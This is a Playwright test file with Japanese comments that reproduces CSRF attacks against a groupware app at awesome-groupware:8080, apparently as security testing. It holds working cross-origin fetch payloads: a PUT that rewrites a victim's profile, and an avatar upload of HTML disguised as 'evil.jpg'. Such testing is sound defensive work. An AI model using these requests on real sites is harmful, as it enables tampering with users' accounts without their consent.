/**
 * CSRF: 別オリジンからのリクエスト
 * ブラウザで別コンテキスト（攻撃者サイト）からフォーム送信を再現する。
 * curlでは再現できない「ブラウザが自動的にCookieを送信する」挙動を検証。
 */
import { test } from '@playwright/test';
import { login, ATTACKER_EMAIL, ATTACKER_PASSWORD } from './helpers';

test.describe('CSRF攻撃', () => {

  test('CSRF: プロフィール更新を別オリジンから実行', async ({ browser }) => {
    // 被害者がログイン済みのコンテキスト
    const victimCtx = await browser.newContext();
    const victimPage = await victimCtx.newPage();
    await login(victimPage, ATTACKER_EMAIL, ATTACKER_PASSWORD);

    // 被害者のユーザーIDを取得
    await victimPage.goto('/users');
    const userLink = victimPage.locator(`a[href*="/users/"]`).first();
    const userId = (await userLink.getAttribute('href') ?? '/users/1').split('/').pop();
    console.log(`[*] 対象ユーザーID: ${userId}`);

    // 攻撃者コンテキスト（別オリジン）から PUT リクエストを送信
    // 被害者のセッションCookieが自動送信される
    const attackerCtx = await browser.newContext({ baseURL: 'http://awesome-groupware:8080' });
    const attackerPage = await attackerCtx.newPage();

    // 攻撃用ページ（別オリジンからの自動サブミット）をシミュレート
    await attackerPage.goto('about:blank');
    const result = await attackerPage.evaluate(async ({ targetUrl, userId }: { targetUrl: string, userId: string }) => {
      const resp = await fetch(`${targetUrl}/users/${userId}`, {
        method: 'PUT',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: 'name=CSRFHacked&bio=compromised',
        credentials: 'include',
      });
      return resp.status;
    }, { targetUrl: 'http://awesome-groupware:8080', userId: userId ?? '1' });

    console.log(`[*] CSRF リクエスト結果: HTTP ${result}`);
    if (result === 200 || result === 302) {
      console.log('[!!!] CSRF成功: CSRFトークンなしでプロフィール更新が通った');
    }

    await victimCtx.close();
    await attackerCtx.close();
  });

  test('CSRF: アバターアップロードを別オリジンから実行', async ({ browser }) => {
    const victimCtx = await browser.newContext();
    const victimPage = await victimCtx.newPage();
    await login(victimPage, ATTACKER_EMAIL, ATTACKER_PASSWORD);

    await victimPage.goto('/users');
    const userLink = victimPage.locator('a[href*="/users/"]').first();
    const userId = (await userLink.getAttribute('href') ?? '/users/1').split('/').pop();

    // multipart/form-data でファイルアップロードを別オリジンから試みる
    const attackerCtx = await browser.newContext();
    const attackerPage = await attackerCtx.newPage();
    await attackerPage.goto('about:blank');

    const status = await attackerPage.evaluate(async ({ targetUrl, userId }: { targetUrl: string, userId: string }) => {
      const form = new FormData();
      const blob = new Blob(['<html>test</html>'], { type: 'image/jpeg' });
      form.append('avatar', blob, 'evil.jpg');
      const resp = await fetch(`${targetUrl}/users/${userId}/avatar`, {
        method: 'POST',
        body: form,
        credentials: 'include',
      });
      return resp.status;
    }, { targetUrl: 'http://awesome-groupware:8080', userId: userId ?? '1' });

    if (status === 200 || status === 302) {
      console.log('[!!!] CSRF: アバターアップロードがCSRFトークンなしで通った');
    }

    await victimCtx.close();
    await attackerCtx.close();
  });
});
